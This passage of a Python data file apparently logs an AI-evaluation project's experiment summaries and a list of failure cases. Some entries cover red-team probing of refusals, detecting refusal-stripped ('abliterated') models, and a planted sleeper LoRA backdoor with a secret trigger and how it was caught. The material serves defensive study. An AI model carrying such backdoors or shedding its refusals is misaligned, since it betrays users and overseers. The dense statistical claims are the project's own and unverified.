    "032": "Pre-registered 6-model / 5-vendor NVIDIA garak v0.18.0 audit (Entry 032 SHA-384 0a06f73c... + Entry 032B expansion SHA-384 9f06feca..., SEED = 20261230, 276 completed attempts, 0 empty responses, 3 logged 360s CPU timeouts; fc51e152 replay 58/58 with 0 false-defended blanks and 42/42 cross-day test-retest parity) paired with 34 SHA-384 events tracing live Gemini 4 Neon and Carbon thinking-token trajectories beside 3 local white-box peers (SHA-384 90f680d2...). H32B.2 passed Holm-Bonferroni (5/15 pairs significant, min p = 4.0e-6): zoe-1/gemma4:e4b (96.0%) beat all five stock vendor families (gemma4 42.9% 23:0, ministral-3:8b 41.2% 20:0, granite4:3b 46.0% 23:1, nemotron-3 56.0% 17:0, qwen3.5 70.0% 14:1). Live Gemini 4 Neon surged 39.2x (152 -> 5,955 thinking tokens) on AGY-TRAP-02 converging within 0.4% of Carbon medium (5,930) under strict P15.2 boundaries (gamma_id_weights=0, logprobs_available=false, hidden_cot_text_exposed=false). Replicated F35 across 5 stock vendors (3/5 inverted < 0.50: granite4 0.3382, nemotron-3 0.3506, gemma4 0.4722; 0/5 >= 0.65; 5-family VPIN mean 0.4729).",
    "033": "Pre-registered 4-tier Gemini Helium continuous-thread Observer-Effect study (SHA-384 39256508..., SEED = 20261233, 52 hosted Helium turns + 22 local white-box Ollama runs + SymPy Theorems 59-61 verified to 0 residual, strict P15.2 boundary gamma_id_weights=0, logprobs_available=false, hidden_cot_text_exposed=false). H33.3 passed Holm-Bonferroni (p=0.0117): 5-char ambiguous prompts surged per-turn thinking +65.62 tok above clear affect, predicted at $0.00 by local Cross-Family VPIN jumping 36.8x (0.0231 -> 0.8501). T12 zero-scrollback blind provenance hit 4/4 (100%, 0/4 length bias, T12 thinking 236 -> 399 -> 797 -> 3,102 tok). Honestly logged F36: non-monotonic Low->Medium step cliff (47.5 vs 44.1 -> High 261.7 -> XHigh 475.0, Low vs XHigh AUROC 1.0000) and NULL Observer Effect (-32.95 tok, p=0.2901) once cumulative --resume session counters are first-differenced.",
    "034": "Pre-registered complete Gemini 4 Quartet evaluation (SHA-384 11acdec9..., SEED = 20261234, 264 isolated hosted turns across Neon, Carbon, Helium, and Hydrogen + 78 local white-box Ollama runs + SymPy Theorems 62-64 verified to 0 residual, strict P15.2 boundary gamma_id_weights=0, logprobs_available=false, hidden_cot_text_exposed=false). All four families saturated blind N=24 at 24/24 (100%) while local 4B peers scored 45.8%-50.0%; same-lineage gemma4:e4b 1-Phi_4 beat zero-lineage mean on 4/4 families (+0.408/+0.383/+0.335/+0.240; Hydrogen convex blend +0.431); honestly logged ceiling-saturated undefined AUROC and F37a-d (Carbon low 0 thk, Helium GSM8K-041 dip, BPE IM/IMP VPIN mismatch, and 180s AGY-TRAP-02 anchor clips).",
    "035": "Pre-registered Hard-Boundary evaluation (SHA-384 9709e53f..., SEED = 20261235, N=32 disjoint blind items across 4 strata x 8, 284 isolated hosted Gemini 4 Quartet turns + 96 local multi-token white-box probes, 0 timeouts, 0 tool calls, SymPy Theorems 65-67 verified to 0 residual, strict P15.2 gamma_id_weights=0). Canonical BPE-invariant VPIN_canon eliminated 4/4 F37c false alarms (E034 AUROC 0.602 -> 0.969, E-AURC -88.6%) and recovered 40 dual prefix-collision pairs (E035 rho -0.373 -> +0.676, AUROC 0.516 -> 0.968). Carbon de-saturated Low 21/32 (65.6%) -> High 31/32 (96.9%, 11:1, Holm p = 0.0254; thk=0 5/16 vs thk>0 16/16), while Neon, Helium, and Hydrogen hit 32/32; Theorem 63 predicted hosted thinking on 4/4 families (Holm p <= 0.0112); honestly logged F38a-d.",
    "036": "Pre-registered 10-model x 45-probe = 450 white-box attestation study (SHA-384 4ae493c7..., SEED = 20261236, SymPy Theorems 68-70 zero residual, 0 raw S_harm text stored, zero_backdoor_guarantee=False). Caught both real public HF abliterated GGUFs (gemma2-2b & Qwen3.5-4B: 15:0 refusal collapse, Holm p=0.000122, 14/15 benign intact) with S_harm VPIN_canon 0.904/0.995 vs S_benign 0.0003/0.0048 (p=6.76e-6) and base-free zero-lineage peer AUROC 1.0000 ckpt / 0.9526 item; logged 3 Theorem 69 thin-margin refusals and F39a-c.",
    "037": "Pre-registered 18-checkpoint x 60-probe = 1,080 PTQ study (SHA-384 cd9719cf..., SEED = 20261237, Theorems 71-73 zero residual, 0 raw S_harm stored). Proved 4x safe-bit floor spread (Granite4 SSM 4b, Gemma4 PLE 8b, Qwen2.5-3B 16b), monotone VPIN degradation (rho=-0.9429/-1.0/-1.0), H37.5 F39c fix (2->0 Modelfile FPs), and F40a-c.",
    "038": "Pre-registered Entry 038 (SHA-384 99fe7b54..., SEED = 20261238, Theorems 74-76 zero residual = 76 cumulative OMR proofs, Check 16/16). Solves F40a abrupt flips with base-free peer D_JS (AUROC 0.9538, 18/19 caught) and F40b collapsed refusers with Joint Pareto gating (3->0 FP), proves <0.4 us Core-3 C99 isolation under 64 MiB DRAM load, and cuts 500-cycle RRR memory error propagation 4.1x (41.3%->10.0%) while logging F41a-d.",
    "039": "Pre-registered Entry 039 (SHA-384 4aa116b6..., SEED = 20261239, Theorems 77-79 zero residual = 79 cumulative OMR proofs, Check 17/17). Across 200 multi-sentence GSM8K trajectories, fixed k=3 cross-species splicing cut wall-clock 41.8% vs Dense (kappa_wall=0.582x) yet dropped SSM accuracy 76%->68% (1:5, tying Random 6:6), proving Split-Brain Continuation Shock (+0.1315 Phi_4, p=0.0001), 88.2% lexical-prose hijacking (F42d), and the F42b Mid-Integer Guillotine (10/38 vs 1/38 broken, Fisher p=0.0067).",
    "040": "Pre-registered Entry 040 (SHA-384 5c58a856..., file e67419ae..., SEED = 20261240, Theorems 80-82 zero residual = 82 cumulative OMR proofs, 175 GSM8K trajectories across Granite-4 SSM & NVIDIA Nemotron-3-Nano SSM). Track A Granite A2 clause-gated splicing lifted accuracy 68%->78% (39/50, 6:1 vs naive, 2:1 vs solo SSM 76%) at 0.564x Dense wall-clock (9.96s vs 17.65s); A1 cut re-entry shock -62.7% (p=0.0010). Honestly logged H40.1/H40.4 falsifications including Nemotron 1-digit tokenizer converse confirmation (24/25 naive, 0 breakages) and F43a-c.",
}

ENTRY_BENCH_TAB: dict[str, str] = {
    "040": "entry040",
    "039": "entry039",
    "037": "entry037",
    "038": "entry038",
    "036": "entry036",
    "034": "entry034",
    "035": "entry035",
    "033": "entry033",
    "032": "entry032",
    "031": "entry031",
    "030": "entry030",
    "029": "entry029",
    "028": "entry028",
    "027": "entry027",
    "026": "entry026",
    "025": "entry025b",
    "024": "entry024",
    "023": "entry023",
}

COUNTEREXAMPLES = [
    ("F1", "004", "routing", "Threshold Discontinuity Jump Variance", "Raw indicator A_tau(p) exhibits high jump variance near p(x) = tau minus epsilon.", "Lipschitz bandpass K_band(p) stabilizes threshold transitions."),
    ("F2", "004", "routing", "Bistable CFTP Non-Coalescence", "Symmetric bistable chains fail to coalesce within finite budget T = 12.", "Used as a crisp halting diagnostic for unresolved structural ambiguity."),
    ("F3", "004", "routing", "Gustafson Non-Identifiable API Floor", "Additional API samples cannot shrink structural weight non-identifiability (gamma_ID = 0).", "Separates GATHER_MORE_SAMPLES from ESCALATE_NEW_MODEL and bounds external readout claims."),
    ("F4", "005", "routing", "Negative Log-Odds Differential Entropy", "Coordinate rescaling drove differential entropy strictly negative on gemma4:e2b (h = -1.220 bits).", "Replaced unbounded differential entropy with scale-invariant bounds and discrete Phi_4."),
    ("F5", "007", "quantization", "Float32 Logit Soft-Cap Ceiling Saturation", "Soft-cap c = 30.0 permits 1 - p1 approx 2.24e-21, saturating binary32 p1 == 1.0 whenever c >= 12 ln 2.", "Proven in SymPy Theorem M2; upstream cross-family verification bypasses ceiling saturation."),
    ("F6", "009", "routing", "BPE Discourse-Glue Stylistic Branching", "Pre-registered hypothesis H9.1 (word-onset VMR > 1.0) failed because discourse glue branches stylistically.", "Separated stylistic branching from factual disagreement via claim-level stereo."),
    ("F7", "010", "routing", "Conditional Transfer Entropy Self-Masking", "Deterministic persistence autocorrelation (rho_ii = 0.6679) masked lag-1 conditional transfer entropy.", "Replaced lag-1 TE with Cooper-Harvey-Kennedy immediate dominators for taint quarantine."),
    ("F8", "014", "routing", "Unweighted 50/50 Cross-Family Dilution", "Equal 50/50 pooling of a 40.3% fast referee with a 95.3% reasoning referee caused 6 of 7 steering losses.", "Out-of-fold inverse-Brier weighting removed 6/6 F8 losses and cut slate Brier by 66.2%."),
    ("F9", "015", "cloud", "Closed-Server Hidden Thinking-Toggle Dropout", "Google Cloud gemini-3.5-flash-lite silently set thoughts = 0 on 18/90 (20%) hard queries (accuracy 95.8% -> 50.0%, 23.0x odds).", "External prompt gating woke thinking back up (0 -> 374..929 tokens) and rescued 6/6 items."),
    ("F10", "019", "quantization", "Edge 270M Function-Caller Spillover", "Zero-shot functiongemma leaked raw call:shell_exec{...} into message.content on 14/18 (77.8%) prompts.", "Dominator firewall blocked 14/14 (100%); rank-8 LoRA cut held-out spillover from 10/24 to 0/24."),
    ("F11", "019", "benchmarks", "Bi-Encoder Embedding Polarity Blindness", "EmbeddingGemma and Qwen3-Embedding hit 0.9987 AUROC on topical RAG yet fell to 0.354-0.486 on negated claims.", "Assigned embeddings strictly to topical RAG while 3-family generative stereo handles factuality."),
    ("F12", "021", "quantization", "llama.cpp SentencePiece Prepend & Stop-Tag Drift", "Naive BPE prepend_scheme=never and wrong stop token broke live micro-LoRA parity inside Ollama.", "Aligned prepend_scheme=always and end_of_turn token 106, lifting unseen GEM-8 to 24/24 with 0/24 spillover."),
    ("F13", "022", "quantization", "Prompt-Echo Lexical Overlap Inflation", "Whole-sentence Jaccard scored ~0.82 when TinyLlama echoed prompt boilerplate around a single swapped entity.", "Prompt-Subtracted Novel-Token Jaccard dropped overlap to 0.000, lifting stereo rescue 4/8 -> 8/8."),
    ("F14", "022", "quantization", "4-Bit Q4_0 LoRA Quantization Erasure", "Merging rank-8 LoRA deltas (||dW||_rms ~ 4e-4) into 4-bit Q4_0 erased >90% of the update (cos = 0.091).", "Mixed-precision Q4_0 + F16 GGUF patcher upcasts 48 patched tensors (cos = 0.99997), lifting solo repair 12:0."),
    ("F15", "023", "benchmarks", "TruthfulQA Placebo Mirage", "Neutral slow-down placebo tied peer steering on 4-choice TruthfulQA (81 vs 80/100) because 7/11 answers sat in top-2 logits.", "Mandated Length-Matched Placebo controls; proved steering beats placebo on Mamba-2 SSM in Entry 024 (Holm p = 0.0381)."),
    ("F16", "023", "benchmarks", "Shared-Myth Self-Consistency Blindness", "Nature 2024 Semantic Entropy (0.6363) and Self-Consistency (0.6398) fell ~14 AUROC points on myths repeated 4/4 times.", "Zero-logprob Cross-Family VPIN achieved 0.9618 AUROC on TruthfulQA and 0.9688 combined."),
    ("F17", "024", "benchmarks", "Domain-Bifurcated Cognitive Brake", "Neutral pause prompts helped folk-myth TruthfulQA (+7 Dense, +5 SSM) yet hurt hard 10-choice STEM (-5 Dense, -1 SSM).", "Pure M7 NO_TRADE beat M8 on hard_facts_150 (97 vs 87 Placebo, p = 0.0213), proving brakes must be domain-gated."),
    ("F18", "024", "benchmarks", "10-Choice Self-Consistency Collapse", "K = 4 (T = 0.7) Self-Consistency dropped ministral-3:8b by -21 items (128 -> 107/200; 45 -> 33/100 MMLU-Pro).", "Single-pass 1 - Phi_4 beat K = 4 Nature SE by +14.85 AUROC points on 10-choice MMLU-Pro (0.7952 vs 0.6467)."),
    ("F19", "025", "benchmarks", "Phantom-Word Sharpness Inversion in Speech ASR", "Whisper hallucinated 'You' on 24/30 (80%) silence/hum traps with high sharpness, inverting single-model 1 - Phi_4 to 0.2107 AUROC.", "Cross-Architecture Audio VPIN vs CTC wav2vec2 and moonshine hit 1.0000 AUROC on phantom traps (0.9588 across all 200 clips)."),
    ("F20", "025", "benchmarks", "0 dB Acoustic-vs-Language-Prior Asymmetry", "At 0 dB SNR, pure-CTC wav2vec2-base-960h collapsed to 0.720 WER vs Whisper 0.137, yet Whisper fabricated 24/30 silence phantoms while wav2vec2 emitted 0/30.", "Paired acoustic-CTC and seq2seq-prior disagreement scaled VPIN monotonically from 0.044 (15 dB) to 0.628 (traps), passing 3/3 Holm tests (p = 0.0015)."),
    ("F21", "025", "benchmarks", "Visual Prior Blind-Guess Inversion", "On blank/noise scans, medgemma2:latest emitted sharp guesses on 183/200 (91.5%, Phi_4 = 0.9687), inverting native 1 - Phi_4 error detection to 0.4671 AUROC.", "Contrastive PubMedCLIP dropped blind guesses to 18/200 (9.0%, Phi_4 = 0.6734), and Cross-Family Vision VPIN reached 0.7809 AUROC (Holm p = 0.0020)."),
    ("F22", "025", "benchmarks", "Corner-Stamp Delta Blindness", "Synthetic corner stamps flipped medgemma2:latest on 26/200 scans (13.0%: 15 broken, 10 rescued), yet stamp_delta_phi4 scored only 0.5130 AUROC (p = 0.7536).", "Paired cross-family VPIN over clean scans separated true errors without relying on local perturbation sharpness."),
    ("F23", "026", "benchmarks", "In-Domain Sharpness vs. Camera-Trap Blindness", "Weather-Image-Classification SigLIP caught clean errors at 0.8310 AUROC via 1 - Phi_4, yet emitted 34/50 (68.0%) blind guesses on lens-cap/whiteout/static traps at identical sharpness (0.8033 vs 0.8026), collapsing trap detection to 0.4912 AUROC.", "Separating in-domain calibration from zero-signal camera-trap immunity requires cross-architecture peers or explicit null classes."),
    ("F24", "026", "benchmarks", "Bifurcated Time-Series Sensor-Fault Cancellation", "On Chronos-T5 4,096-bin ERA5 weather forecasting, frozen flatline sensors drove Phi_4 upward (0.156 -> 0.997) while white noise/spikes drove Phi_4 downward (0.156 -> 0.010), canceling one-sided alarms to 0.5818 combined AUROC.", "Two-sided bandpass bounds (tau_min <= Phi_4 <= tau_max) prevent sign cancellation; noise+spike detection alone reaches 0.8815 AUROC (1 - Phi_4) and 0.7336 Scale JS."),
    ("F25", "026", "benchmarks", "Shared-Uniform-Collapse VPIN Inversion", "On random amino-acid noise, TU Munich ProtBERT and ESM-2 peers all collapsed honestly to the same uniform distribution (JS -> 0) while differing by capacity on real proteins (80% vs 18%), inverting protein VPIN to 0.1668 AUROC (Holm p = 0.0020).", "Single-model 1 - Phi_4 excels under honest uniform collapse (0.9992 ProtBERT, 0.9646 ESM-2 35M), proving a crisp complementarity law with VPIN."),
    ("F26", "028", "quantization", "MobileNetV3 Per-Tensor INT8 Cliff & RT-DETRv2 [0.25, 0.47] Trap Band", "Per-tensor static QDQ INT8 dropped TexasInstruments/MobileNetV3-Classification by -29.5 pp (83.5% -> 54.0%, Phi_4 0.619 -> 0.327), while RT-DETRv2-S fired 26/50 (52.0%) dead-camera phantoms strictly inside [0.25, 0.47].", "Per-channel static QDQ INT8 recovered MobileNetV3 to 79.0% (+25.0 pp at 6.0 MB, Phi_4 0.541), while a 0.50 floor (+8.8 F1), Detection VPIN, or <0.2 ms sensor watchdog cut RT-DETRv2 phantoms 26/50 -> 0/50."),
    ("F27", "028", "quantization", "Naive ORT QDQ Node-Exclusion Scale-Chain Break", "Excluding 35 depthwise/HardSwish nodes inside ORT QDQ broke requantization scale chains and degraded MobileNetV3 from 79.0% -> 51.5% (13.7 MB) and DINOv2 from 85.0% -> 82.5% (53.7 MB).", "Zero-label Phi_4 flagged the regression immediately (0.541 -> 0.350), confirming full per-channel QDQ beats naive partial exclusion."),
    ("F28", "027", "benchmarks", "High-Ceiling Non-MCQ Power Limit & Minority Scout Override", "On untouched GSM8K + HumanEval (87% M1 ceiling, N = 100), M7 NO_TRADE lifted accuracy 87 -> 93/100 (7:1 vs Base, p = 0.0703) yet missed alpha = 0.05 on H27.4 after a single 2/3 scout override on GSM8K-020; on HumanEval alone, logprob P(True) (0.8997) edged docstring-probe Behavioral VPIN (0.8509).", "M7 still beat Length-Matched Placebo 7:0 (93 vs 86/100, p = 0.0156) while staying 86% silent, and VPIN cut combined 70%-coverage risk from 13.0% -> 1.43% (0.9182 AUROC, 3/4 Holm PASS)."),
    ("F29", "029", "quantization", "Equal-Rank Benign vs. Sleeper LoRA Static SVD Overlap", "Benign rank-8 LoRA (gem-functiongemma, 85.9% top-8 SVD energy, eff_rank 13.44) and sandboxed rank-8 sleeper LoRA (90.8% top-8 SVD energy, eff_rank 7.75) edited the exact same 72 Q8_0 attention projections, proving static weight diffs alone confirm an edit happened without separating benign from malicious intent.", "Paired static Layer 1 inspection with live zero-trigger Layer 3 Cross-Family Tool VPIN (1.0000 AUROC) and Layer 4 Dominator CLR Firewall containment (100%)."),
    ("F30", "029", "benchmarks", "Unknown Secret-Nonce Pre-Deployment Fuzzer Blind Spot", "Per Goldwasser et al. (FOCS 2022) and Theorem 1 (gamma_ID = 0), Layer 2 commodity trigger fuzzing predicted 0% of the withheld secret nonce XK-9417-ORBIT pre-deployment, and benign Model B suffered F10 spillover under omitted system prompts (H29.2 p_holm = 0.0686).", "At runtime, Layer 3 Cross-Family Tool VPIN caught 9/9 (100%) unknown-nonce triggers at 1.000 VPIN (0/107 benign FP, p_holm = 0.0002) and Layer 4 Dominator CLR Firewall blocked 9/9 (100%) before host execution."),
    ("F31", "030", "routing", "Deceptive Early Lock-In During Mid-Thought Preemption", "Single-model Halbwachs preemption (P3) locked onto premature wrong early answers 11 times across 180 trajectories (9 on gemma4:e4b, 2 on nemotron-3-nano:4b) and lost 30 late aha flips vs 14 overthinking rescues (pooled -8.89 pp, Theorem 54 residual = 0.0).", "Requiring cross-family VPIN agreement before early commit (P4) cut premature wrong commits from 11 to 3 (8:0, Holm p = 0.0234) while raising net token savings to 45.37%."),
    ("F32", "030", "benchmarks", "Fluency vs. Epistemic Certainty Decoupling Inside <think> Streams", "Mean token sharpness inside streaming <think> prose scored only 0.5010 AUROC (coin flip) across 180 trajectories because fluent reasoning sentences produce sharp next-token predictions even on wrong derivations.", "Forcing an explicit </think> answer prefix probe recovers genuine epistemic sharpness at 0.7899 AUROC (+28.89 pts, Holm p = 0.0008)."),
    ("F33", "031", "benchmarks", "Sharpness-Collapse Brier Illusion in Calibration LoRA", "On tinyllama:1.1b (8/48 train MCQ accuracy), 6-layer late LoRA + Theorem 56 differentiable Phi_4 loss cut HF100 Multiclass Brier by -0.1301 (95% CI [-0.2466, -0.0109]) and drove overconfident errors 2 -> 0, yet achieved this via global logit flattening that shrank the Phi_4 discrimination gap 4x (+0.0526 -> +0.0133; Fresh50 AUROC 0.6146 -> 0.5082).", "Proved in Theorem 58 (critical error threshold 3/8 for K = 4): always evaluate calibration fine-tunes jointly with 1 - Phi_4 AUROC and correct-minus-wrong sharpness gap, never Brier alone."),
    ("F34", "031", "quantization", "Early-Layer Representation Fracture & 6-Layer Refusal Capacity Floor", "At an identical 24-tensor (614,400-param, 50% of Entry 024) budget, Early L0..L5 dropped HF100 accuracy 24 -> 17/100 with 0/16 trap abstentions and leaked raw <|system|> tags, Mid L8..L13 inverted Fresh50 AUROC below chance (0.3683), and Late L16..L21 alone achieved only 2/16 traps.", "Confirms L10..L15 mid-to-late bridge layers are required alongside L16..L21 (Entry 024's 12-layer 48-tensor F16 budget) for clean 1.1B refusal formatting without sacrificing 1 - Phi_4 calibration."),
    ("F35", "032", "benchmarks", "First-Token Adversarial Compliance Sharpness Inversion (5-Family Replicated)", "Across 276 NVIDIA garak v0.18.0 red-team probes over 5 independent stock vendor families (0 empty responses; 412 matched C(5,2)=10 cross-family simplex pairs), stock models committed sharply on token 1 both when complying with attacks and when refusing: 3/5 inverted below chance (granite4:3b 0.3382, nemotron-3-nano:4b 0.3506, gemma4:e4b 0.4722), 2/5 hovered near chance (qwen3.5:4b 0.5829, ministral-3:8b 0.5821), and 0/5 reached >= 0.65 (mean 1 - Phi_4 = 0.4652, 5-family VPIN = 0.4729).", "Adversarial defense requires policy/semantic refusal wrappers (zoe-1/gemma4:e4b reached 96.0%, beating all 5 stock vendors 5/15 Holm p = 4.0e-6 and restoring 1 - Phi_4 AUROC to 0.8235) and Dominator CLR containment, never first-token sharpness alone."),
    ("F36", "033", "benchmarks", "Cumulative --resume Token Confounding & Low-to-Medium Effort Non-Monotonicity", "Resumed CLI sessions report cumulative session token counters in result.stats that would fabricate a false +200% Observer Effect if compared naively across halves; after exact per-turn first-differencing, Gemini Helium showed NULL Observer Effect (-32.95 thinking tok, p_holm=0.2901) and a non-monotonic Low->Medium step cliff (47.5 vs 44.1 -> High 261.7 -> XHigh 475.0).", "Always first-difference cumulative --resume usage counters per turn and model reasoning effort tiers as a step-cliff rather than a linear low-to-medium ramp (Low vs XHigh AUROC = 1.0000, Cohen d' = 1.87)."),
    ("F37", "034", "benchmarks", "Gemini 4 Quartet Ceiling Saturation, Zero-Token Floor, BPE Split VPIN & 180s Anchor Clips", "Across 264 hosted Gemini 4 Quartet turns (Neon, Carbon, Helium, Hydrogen) on N=24 blind items, all four families saturated at 24/24 (0 hosted errors -> undefined AUROC); Carbon low emitted 0 thinking tokens on 24/24 items (F37a); Helium dipped Medium 348 -> High 266 on GSM8K-041 (F37b); 4/24 blind spiral traps had 100% canonical IMPOSSIBLE agreement yet raw first-token VPIN >= 0.665 due to IM vs IMP BPE splitting (F37c); and AGY-TRAP-02 still hit 180s CLI_ERROR on Carbon high and Neon xhigh (F37d).", "Pair raw first-token VPIN with BPE-invariant canonical disagreement, budget 180s+ timeouts for adversarial xhigh traps, and escalate to harder multi-step frontier benchmarks where hosted models incur non-zero error rates."),
    ("F38", "035", "benchmarks", "Hard-Boundary Zero-Thinking Collapse, Overthinking Reversal & Local-4B Cross-Boundary Gap", "On N=32 Hard-Boundary items, Carbon low dropped to thinking_tokens=0 on 16/32 items and collapsed to 5/16 (31.2%) vs 16/16 (100%) when thinking_tokens>0 (F38a); 1/4 staircase items dipped non-monotonically on Neon, Carbon, and Helium (F38b); Carbon high overthought HB-BOUND-04 (4,899 thk -> pred=2 vs IMPOSSIBLE solved by low/medium, F38c); and local 4B white-box proxies (9.4%-18.8% acc) transferred near chance to Carbon low's thk=0 errors (VPIN_canon 0.5202 vs hosted_low_high_flip 0.9957 and -thinking_tokens 0.9786, F38d).", "Enforce thinking_tokens > 0 or route directly to Neon/Helium/Hydrogen low (32/32 at 10.2s-18.4s; Theorem 64 direct frontier beats oracle Carbon low cascade), use VPIN_canon for local error gating (0.9688/0.9677 AUROC), and use Theorem 63 convex blend for thinking-budget estimation (4/4 Holm p <= 0.0112)."),
    ("F39", "036", "benchmarks", "MCQ-LoRA Format Collapse, Stock Refusal Heterogeneity & Modelfile Comment False Positives", "TinyLlama MCQ LoRA v2 dropped 6/15->0/15 on open-ended S_benign (F39a); unmodified stock checkpoints ranged 0/15-15/15 on S_harm (ministral-3:8b 8/15 = 53.3%, F39b); and official Ollama Modelfile comments in granite4:3b (Go doc URL) and ministral-3:8b ('fetch') tripped Layer-1 static regex rules (F39c).", "Separate format collapse into FAIL_CAPABILITY_COLLAPSE, use multi-vendor peer consensus (1.0000 ckpt / 0.9526 item AUROC), strip Go template comments in Layer 1, and enforce Theorem 70 runtime interposition (zero_backdoor_guarantee=False)."),
    ("F40", "037", "quantization", "Abrupt PTQ Flips, Refusal-Masked Utility Collapse & 4x Architecture Floor Spread", "Across 18 PTQ checkpoints, 19/37 flips jumped abruptly from sharp Phi_4 > 0.92 (F40a); Gemma 4 E2B held 100% refusal to 2-bit while MCQ dropped 80.0%->33.3% and Brier rose 0.3578->0.9637 (F40b); and safe quantization floors spanned 4x (Granite4 4b, Gemma4 8b, Qwen2.5-3B 16b, F40c).", "Gate quantization per architecture via gem-dashboard ptq-audit (MCQ + Brier + VPIN + refusal jointly) instead of universal 4-bit defaults or refusal-only checks."),
    ("F41", "038", "quantization", "2-Bit Peer Co-Collapse, Reboot-Volatile L2 CAT Provisioning & Uncapped RRR Attractor Collapse", "Co-quantizing peers to 2-bit dropped 1/19 F40a flips below 0.25 bits (PTQ-CAL-09 D_JS=0.2022, F41a); Linux /sys/fs/resctrl and vm.nr_hugepages reset on reboot requiring operator provisioning (F41b); uncapped global RRR sleep collapsed onto 1/6 clusters (12.0% prec@5, F41c); and beta=0.25 without a rare-signal floor pruned 50/50 rare episodic traces (F41d).", "Anchor peer witnesses at calibrated rungs (>= Q4_K_M/Q8_0), run scripts/setup_intel_silicon.sh for persistent hugepages, and enforce Swellmark lateral-inhibition basin capping + a 15% bounded episodic niche in RRR sleep (63.3% prec@5, 10.0% err@5)."),
    ("F42", "039", "routing", "Split-Brain Token Rejection, Cross-Tokenizer Mid-Integer Guillotine & Lexical-Prose Gate Hijacking", "Mid-sentence fixed k=3 splicing from 96% Dense (ministral-3:8b, 1-digit Tekken BPE) into 76% Hybrid Mamba-2 SSM (granite-4.0-h-micro, multi-digit BPE) dropped accuracy to 68% (1:5 vs SSM, F42a), spiked re-entry shock +0.1315 Phi_4 / +0.566b (p=0.0001), fired 88.2% on lexical prose (F42d), and sliced multi-digit integers mid-number causing 10/38 (26.3%) vs 1/38 (2.6%) collateral breakages (Fisher p=0.0067, F42b).", "Replace fixed token budgets with lexeme-complete delimiter alignment (extending donor spans past trailing digits) and restrict mid-sentence handoffs to numeric/operator pivots rather than stylistic prose forks."),
    ("F43", "040", "routing", "Clean-Seam Plan-Switch Divergence, Sharp Host Error Miss & Clause-Horizon Latency Tail (F43a-c)", "Across 175 GSM8K trajectories, lexeme-complete A1 cut re-entry shock -62.7% (p=0.0010) yet still suffered clean-seam plan-switch breakages (GSM8K-012, F43a); Granite committed sharply on 10 unrescued arithmetic errors including GSM8K-029 with 0 splices (F43b); extended k_max=18 clauses slowed 2/50 items past Dense despite 0.564x mean latency (F43c); and Nemotron's 1-digit tokenizer falsified H40.4 (24/25 naive, 0 breakages).", "Match tokenizer numeric granularity before cross-species splicing, pair host sharpness with cross-family VPIN verification to catch overconfident arithmetic errors, and cap per-clause donor horizons to bound tail latency."),
    ("F44", "041", "benchmarks", "Zero DAQ Summary Counters vs. Live Rawbursts, Unmapped WDB Streams & Static eFUSE Non-Identifiability (F44a-c)", "Redacted 776,012-line ROOT history showed 1,439/1,439 zero software summary counters despite 6,878 live HSIO rawbursts (F44a); WDB left 360/363 streams unmapped while Endeavour reached 0/6 RDCMD reads (F44b); and static containers cannot verify on-chip eFUSE state (F44c).", "Route zero-counter mismatches to ABSTAIN (BF_10=1.0), verify hardware behavior on raw capture streams, and separate static container proofs from live silicon eFUSE claims."),
    ("F45", "043", "benchmarks", "Soft-LLR Single-Bit Tail Over-Commit (Closed E044), Balanced 2-Bit Aliasing & Sycophancy Trap Lock-In (F45a-b)", "Raw soft-LLR decoding over-committed single-bit tails vs hard abort (F45a, closed in Entry 044); balanced 2-bit LCB flips aliased 1,056/1,904 = 55.46% (F45b); and Entry 045 logged 4 overconfident sycophancy trap lock-ins.", "Enforce Dual-Gate Soft-LLR Conjunction (-51.33% OOS silent errors across 400k trials), pair 2-bit wire checks with CRC-8 MAC, and apply SWR_gate to cut sycophancy flips 32.1%->0.0%."),
    ("F46", "044", "benchmarks", "Rare-Event 6 dB AWGN Variance, Balanced 2-Bit False BCR & Shared Bug-Radar Pretraining Blind Spots (F46a-b)", "Entry 044 logged rare-event 6 dB AWGN variance (F46a) and a live RTL witness of balanced 2-bit false BCR on 0x69->0x63 (F46b); Entry 046 honestly falsified H46.2 (single-model Phi_4 0.813 > VPIN_ast 0.688) and logged 6 shared pretraining blind spots.", "Require multi-frame pre(FSYNC) sequence validation on serial hardware links and combine single-model Phi_4 with cross-family syntax signals rather than relying on VPIN_ast alone."),
    ("F47", "045", "benchmarks", "Truncated-Stream Tail Envelopes, Versal PSM Monoculture, WDB Deficit & VLM Plot Shortcut (F47a-c)", "Trenz 4.36 GiB observed 64.13% of pieces (u=0.3587 -> TRUNCATED_DEFER, F47a); 8 Versal XSAs shared 1/1 PSM monoculture (F47b); WDB had 99.17% unmapped symbolic deficit (F47c); and Entry 047 caught CERN plot text-prior shortcut VLM-24.", "Compute exact truncated-stream tail-mass intervals before committing, audit shared firmware monocultures explicitly, and apply Paired Target-Masked Gate G_pair (43.3%->0.0% masked false accepts)."),
    ("F48", "048", "quantization", "Upstream Trigger Bottlenecks & Goldwasser-Limit Static Weight Camouflage (F48a-b)", "Entry 048 recovered 304/304 neurons via Hungarian matching (F48a), yet PRESENT S-box / 12-trigger counterexamples exposed 48.5% payload-only ASR at k=2 and Goldwasser-limit static camouflage (E_2 = 27.5% vs 26.9% benign, F48b).", "Combine gauge-invariant Gram lineage and rank-1 SVD causal ablation with live runtime cross-family D_K monitoring (AUROC 1.0000) and pre-execution firewall containment."),
    ("F49", "049", "benchmarks", "Cross-Benchmark Idiomatic Variance in Zero-Execution Code Bug Ranking", "Benign multi-idiom implementations across HumanEval and MBPP shift baseline next-token sharpness without indicating functional bugs.", "Normalize code-radar thresholds per language idiom and pair zero-execution ranking with sandboxed test execution whenever available."),
    ("F50", "050", "benchmarks", "Xilinx 0xFFFFFFFF UserID Monoculture, 1.62 ppm ILA Aperture, CAEN IHEX Aliases & FELIX Trigger Rebound (F50a-d)", "1,329/1,329 Xilinx bitstreams shared factory-default UserID 0xFFFFFFFF alongside 2 truncated images (F50a); 37 .ltx hubs averaged 1.62 ppm observability aperture (F50b); 15 CAEN IHEX files hid 3 SHA-256 aliases (F50c); and post-v4.0 FELIX regmaps rebounded (rho=-0.7024, F50d).", "Stamp unique build IDs into FPGA bitstreams, gate truncated bitstreams at u>0.50 (TRUNCATED_DEFER), verify firmware digests beyond line checksums, and track phase transitions across regmap releases."),
]

MODELS = [
